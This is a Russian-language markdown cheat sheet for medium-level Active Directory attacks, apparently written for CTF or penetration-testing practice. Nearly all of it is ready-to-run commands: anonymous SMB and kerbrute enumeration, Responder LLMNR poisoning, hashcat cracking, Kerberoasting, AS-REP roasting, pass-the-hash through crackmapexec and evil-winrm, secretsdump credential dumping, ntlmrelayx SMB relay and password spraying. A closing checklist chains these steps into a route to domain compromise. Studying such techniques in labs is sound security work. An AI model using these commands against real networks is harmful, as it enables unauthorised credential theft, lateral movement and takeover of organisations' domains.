# Medium 03: Базовая эксплуатация Active Directory

## Философия
Medium AD — это одна учётка → энумерация домена → находка через Kerberos-атаку или простое злоупотребление правами, без сложных цепочек ACL/ADCS (см. hard-файлы для этого).

---

## 1. Разведка без учётки

```bash
# Анонимный доступ к SMB
crackmapexec smb IP -u '' -p '' --shares
enum4linux -a IP

# Перебор имён пользователей без блокировки аккаунтов
kerbrute userenum -d domain.local --dc IP userlist.txt
```

---

## 2. LLMNR/NBT-NS Poisoning для получения первой учётки

```bash
sudo responder -I eth0
```
Ждём, пока какая-то машина в сети ошибочно резолвит имя через broadcast — получаем NetNTLM-хэш.
```bash
hashcat -m 5600 captured_hash.txt rockyou.txt
```

---

## 3. Энумерация домена с одной учёткой

```bash
crackmapexec smb IP -u user -p pass --users
crackmapexec smb IP -u user -p pass --groups
bloodhound-python -u user -p pass -d domain.local -ns IP -c all
```
Загружаем результат в BloodHound GUI, смотрим граф — на medium-уровне путь обычно виден почти сразу.

---

## 4. Kerberoasting

```bash
impacket-GetUserSPNs domain.local/user:pass -dc-ip IP -request
hashcat -m 13100 spn_hashes.txt rockyou.txt
```
**Логика:** учётки сервисов (SPN) часто имеют слабые пароли, установленные давно и никогда не менявшиеся.

---

## 5. AS-REP Roasting

```bash
impacket-GetNPUsers domain.local/ -usersfile users.txt -no-pass -dc-ip IP
hashcat -m 18200 asrep_hashes.txt rockyou.txt
```
**Логика:** пользователи с отключённым Kerberos preauthentication выдают хэш без необходимости знать пароль вообще.

---

## 6. Pass-the-Hash без взлома хэша

```bash
crackmapexec smb IP -u user -H NTLM_HASH
evil-winrm -i IP -u user -H NTLM_HASH
```
Не всегда нужно ломать полученный хэш — можно использовать напрямую.

---

## 7. Простое злоупотребление правами (без сложных ACL-цепочек)

```bash
# Проверка простого членства в привилегированной группе
crackmapexec smb IP -u user -p pass --groups | grep -i admin
```
Если твоя учётка (или через прямое членство) в `Domain Admins`/`Account Operators` — доступ уже есть, дальше просто применяй его:
```bash
impacket-secretsdump domain.local/user:pass@DC_IP
```

---

## 8. SMB-релей (если подпись SMB отключена)

```bash
# Проверка, требует ли DC подписи SMB
nmap --script smb2-security-mode -p 445 IP

# Если подпись не требуется — релей перехваченного хэша
ntlmrelayx.py -tf targets.txt -smb2support
```

---

## 9. Локальный админ через переиспользование пароля (Password Spraying)

```bash
crackmapexec smb targets.txt -u users.txt -p 'Summer2024!' --continue-on-success
```
**Логика:** один пароль против многих учёток — избегает блокировки аккаунта (в отличие от многих паролей против одной учётки).

---

## Чек-лист medium-уровня по AD
```
1. Нет учётки? → Responder + kerbrute userenum
2. Есть одна учётка? → BloodHound-энумерация домена сразу
3. Kerberoasting + AS-REP roasting — всегда пробуй оба
4. Получен хэш? → не обязательно ломать, пробуй Pass-the-Hash
5. SMB signing не требуется? → релей-атака
6. Password spraying как альтернатива брутфорсу одной учётки
```
